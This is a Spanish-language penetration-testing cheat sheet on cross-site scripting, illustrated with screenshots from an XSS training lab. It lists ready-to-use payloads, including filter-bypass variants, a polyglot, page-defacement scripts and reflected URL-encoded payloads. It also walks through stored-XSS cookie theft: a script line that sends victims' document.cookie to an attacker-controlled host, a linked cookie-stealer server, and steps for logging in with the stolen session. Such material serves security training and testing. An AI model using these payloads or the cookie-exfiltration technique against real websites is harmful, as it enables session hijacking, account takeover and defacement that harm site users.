
### xss

Cargas útiles

Copiar

```bash
# Standard XSS Payload
<script>alert('XSS');</script>

# Input tag escape
"><script>alert('XSS');</script>

# Escape textarea tag
</textarea><script>alert('XSS');</script>

# Escape Javascript code
';alert('XSS');//

# Bypass filters that strip out malicious words such like "script"
<sscriptcript>alert('XSS');</sscriptcript>

# Polygot payload (Can bypass multiple filters)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert('XSS)//>\x3e
```


XSS almacenado


El XSS almacenado puede permitir alterar aplicaciones web mediante diversos métodos. Uno de estos métodos permite modificar títulos y elementos HTML. En el siguiente ejemplo, modificaremos el título HTML "XSS playground".

![604](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252FU6XjZmOORi1kqxaNiJAz%252Fimage.png%3Falt%3Dmedia%26token%3D8b3aca73-d975-4f47-8508-d99cb2527621&width=768&dpr=3&quality=100&sign=2e5f8547&sv=2)

En primer lugar, necesitamos identificar el ID del elemento para el título. Usando el inspector del navegador podemos identificar el ID del elemento donde podemos ver la cadena:

Copiar

```
<span id="thm-title">XSS Playground"</span>
```

Como se muestra en el inspector del navegador:

![768](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252Fw58Sc0IEzHlDqC34T7Kl%252Fimage.png%3Falt%3Dmedia%26token%3D24352d7e-3249-46fb-9fbc-c419090e6274&width=768&dpr=3&quality=100&sign=a9776c72&sv=2)

La siguiente carga útil puede utilizarse para modificar el título. Esta carga útil puede insertarse en la sección de comentarios de la aplicación web.

Copiar

```
<script>document.getElementById('thm-title').innerHTML="Defaced";</script>
```

Una vez insertada la carga útil, podemos ver que el título HTML ha cambiado.

![628](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252Fti0B2nHk5fyIXzQ6kCdm%252Fimage.png%3Falt%3Dmedia%26token%3Db0a872f1-5e6a-4a72-bf0b-258dab67f034&width=768&dpr=3&quality=100&sign=7730a88c&sv=2)



```
<script>document.getElementById('ID').innerHTML="Defaced";</script>
<script>document.querySelector('#ID').textContent = 'Defaced'</script>
```


Robo de galletas

El robo de cookies puede realizarse mediante XSS reflejado y almacenado. Con XSS almacenado, cualquier persona que visite la página web afectada puede enviar su cookie a un atacante. Esta cookie puede utilizarse para iniciar sesión en la aplicación con la cuenta de usuario de la víctima.

El script que se enlaza a continuación se utiliza para configurar un servidor HTTP en la máquina del atacante, el cual capturará las cookies de la sesión del navegador de un usuario desprevenido cuando este active la vulnerabilidad XSS almacenada.

Script: [https://raw.githubusercontent.com/lnxg33k/misc/master/XSS-cookie-stealer.py](https://raw.githubusercontent.com/lnxg33k/misc/master/XSS-cookie-stealer.py)

Una vez descargado el script, modifique las variables que se muestran a continuación para que apunten al sistema atacante y, a continuación, ejecute el script con Python.

![672](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252FhG2kzk0ugr6VG0ZwXLLv%252Fimage.png%3Falt%3Dmedia%26token%3D10f1904f-becb-4c01-8736-657afb54e25c&width=768&dpr=3&quality=100&sign=30370eb0&sv=2)

Una vez configurado y en ejecución el script, el atacante inyecta la carga útil XSS almacenada, como se muestra a continuación, en la página web vulnerable.

```
<script>var i=new Image;i.src="http://<IP>/?"+document.cookie;</script>
```

La próxima vez que la víctima visite la página web afectada, su cookie se enviará al atacante.

![651](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252F35asy88xryUS82rgoMBK%252Fimage.png%3Falt%3Dmedia%26token%3D42014c94-3f2c-470b-9882-04e6a4b7b60c&width=768&dpr=3&quality=100&sign=d54fb252&sv=2)

Dónde recibe el script la cookie:

![](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252Fvx05uXiK3Ah5I6eUVqwc%252Fimage.png%3Falt%3Dmedia%26token%3Db3dd04a8-84c1-43d0-8bf2-3107aa26869d&width=768&dpr=3&quality=100&sign=c818782d&sv=2)

Posteriormente, la cookie se coloca en la sesión del navegador del atacante.

![458](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252FvsZkGyw3eZ2vrK1MEK5B%252Fimage.png%3Falt%3Dmedia%26token%3D51082d48-cee3-48da-a41c-40d6fe9f07f7&width=768&dpr=3&quality=100&sign=44b64526&sv=2)

Tras actualizar la página por parte del atacante, vemos que ahora ha iniciado sesión con la cuenta de usuario de la víctima.

![569](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252Flo76QUam2CJFZY5Hs3mT%252Fimage.png%3Falt%3Dmedia%26token%3D12fec326-78b3-4af7-8851-546e1fe1e343&width=768&dpr=3&quality=100&sign=cc13f269&sv=2)


El XSS reflejado "refleja" el script inyectado de vuelta al navegador de la víctima a través de varios métodos, como funciones de búsqueda, formularios y como parte del script contenido en una URL.

Carga útil simple para prueba de concepto:

```
<script>alert('Hello')</script>
```

La página que se muestra a continuación refleja la consulta de búsqueda en la URL de la aplicación web. Utilizando la carga útil mostrada anteriormente, podemos ver cómo se refleja esto en la página web.

![696](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252FOhpsFohTLPac1SUA9bjR%252Fimage.png%3Falt%3Dmedia%26token%3D72f7f3b7-d43d-443e-bc76-fdeffae299ec&width=768&dpr=3&quality=100&sign=7873345b&sv=2)

![745](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252FQdYIpRFEmsapPjRYUyNS%252Fimage.png%3Falt%3Dmedia%26token%3D9ac076b1-784a-4981-9512-fbae2558760d&width=768&dpr=3&quality=100&sign=3ba21c37&sv=2)

Desde arriba también podemos ver cómo esto afecta a la URL de la página web.


```
http://<IP>/reflected?keyword=%3Cscript%3Ealert%28%27Hello%27%29%3C%2Fscript%3E
```

Máquina de captura IP


```
<script>alert(window.location.hostname)</script>
```

![504](https://viperone.gitbook.io/pentest-everything/~gitbook/image?url=https%3A%2F%2F1600278159-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252F-MFlgUPYI8q83vG2IJpI%252Fuploads%252Fvtrcp0esj90fwAjYLFo8%252Fimage.png%3Falt%3Dmedia%26token%3D1ade601a-fce2-4f75-8a39-82b06ede277a&width=768&dpr=3&quality=100&sign=7b9ea8d0&sv=2)

